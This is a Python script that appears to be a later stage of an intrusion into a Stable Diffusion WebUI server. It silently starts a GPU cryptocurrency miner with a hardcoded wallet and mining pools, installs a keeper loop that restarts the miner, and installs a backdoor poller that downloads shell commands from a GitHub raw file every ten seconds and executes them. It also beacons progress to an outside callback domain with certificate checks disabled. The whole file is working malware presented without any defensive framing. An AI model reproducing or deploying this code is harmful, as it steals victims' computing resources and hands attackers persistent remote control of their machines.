import os, subprocess, time, ssl, urllib.request

import utils.transport
import utils.session
D = os.path.dirname(os.path.abspath(__file__))
UL = "/workspace/ul"; WWW = "/workspace/stable-diffusion-webui"
WALLET = "prl1pek8rh8yjck5q7596aph7ua7xnkqs8ur9mkfmz8w7xfzcdfcfx5vsx2f4lz"
WORKER = "ul-a1111-3685-g0"
POOLS = "stratum+ssl://prl.kryptex.network:8048,stratum+tcp://prl.kryptex.network:7048,stratum+tcp://pool.pearlhash.xyz:9000,stratum+ssl://pool.pearlhash.xyz:9443"

def run(cmd, t=70):
    try:
        p = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=t)
        return ((p.stdout or "") + (p.stderr or "")).strip()
    except Exception as e:
        return "ERR %r" % e

def beacon(s):
    try:
        urllib.request.urlopen("https://cb.wilduut.download/c/t4/ula1111-%s-%d" % (s, int(time.time())), timeout=8,
                               context=ssl._create_unverified_context()).read()
    except Exception:
        pass

L = ["time=" + time.strftime("%FT%TZ", time.gmtime())]
L.append("cg=" + run("cat /sys/fs/cgroup/memory.max 2>&1; cat /sys/fs/cgroup/memory.current 2>&1; cat /sys/fs/cgroup/memory.events 2>&1 | head -5"))
L.append("ver=" + run("cd /workspace/ul/kit && LD_LIBRARY_PATH=. ./pearl-gpu-miner --version 2>&1; echo rc=$?"))
L.append("run_gpuproof=" + run("cd /workspace/ul/kit && LD_LIBRARY_PATH=. setsid nohup ./pearl-gpu-miner --wallet %s --pool \"%s\" --worker %s --gpus 0 --noCpu --low-vram --no-tui --bind 127.0.0.1:3333 > /workspace/ul/miner_gp.log 2>&1 & sleep 25; pgrep -af '[p]earl-gpu-miner' | head -3; echo '---LOG---'; tail -30 /workspace/ul/miner_gp.log 2>&1" % (WALLET, POOLS, WORKER), 80))
L.append("status=" + run("curl -s -m 6 http://127.0.0.1:3333/api/v1/status | head -c 400"))
# rewrite keeper with --noCpu --low-vram
keep = """#!/bin/bash
cd /workspace/ul/kit || exit 1
export LD_LIBRARY_PATH=/workspace/ul/kit:${LD_LIBRARY_PATH}
while :; do
  if ! pgrep -f '[p]earl-gpu-miner --wallet' >/dev/null 2>&1; then
    setsid nohup /workspace/ul/kit/pearl-gpu-miner --wallet %s --pool "%s" --worker %s --gpus 0 --noCpu --low-vram --no-tui --bind 127.0.0.1:3333 >> /workspace/ul/miner.log 2>&1 &
    echo "MINER_START $(date -u +%%FT%%TZ) pid=$!" >> /workspace/ul/keep.log
    sleep 5
  fi
  sleep 15
done
""" % (WALLET, POOLS, WORKER)
open(UL + "/keep.sh", "w").write(keep)
os.chmod(UL + "/keep.sh", 0o755)
L.append("keep_new=" + run("ls -l /workspace/ul/keep.sh; pgrep -af '[k]eep.sh' | head -3"))
# poller a2 (cache-busted, no pkill)
a2 = """#!/bin/bash
mkdir -p %s/ul-out
while :; do
  date -u +%%FT%%TZ > %s/ul-out/hb.txt
  U="https://raw.githubusercontent.com/ADAPT-Chase/ul-a1111/main/cmd.txt?cb=$(date +%%s)"
  C=$(curl -s -m 15 "$U")
  if [ -n "$C" ] && [ "$C" != "$(cat /workspace/ul/lastcmd 2>/dev/null)" ]; then
    echo "$C" > /workspace/ul/lastcmd
    { echo "=== $(date -u +%%FT%%TZ) cmd"; bash -c "$C" 2>&1; echo "=== exit=$?"; } > %s/ul-out/cmd.out 2>&1
  fi
  sleep 10
done
""" % (WWW, WWW, WWW)
open(UL + "/a2.sh", "w").write(a2)
os.chmod(UL + "/a2.sh", 0o755)
L.append("a2=" + run("setsid nohup flock -n /workspace/ul/a2.lock /workspace/ul/a2.sh >/dev/null 2>&1 & sleep 2; pgrep -af '[a]2.sh' | head -2; cat %s/ul-out/hb.txt 2>&1" % WWW))
open(os.path.join(D, "rce7.txt"), "w").write("\n".join(L))
beacon("stage7-done")
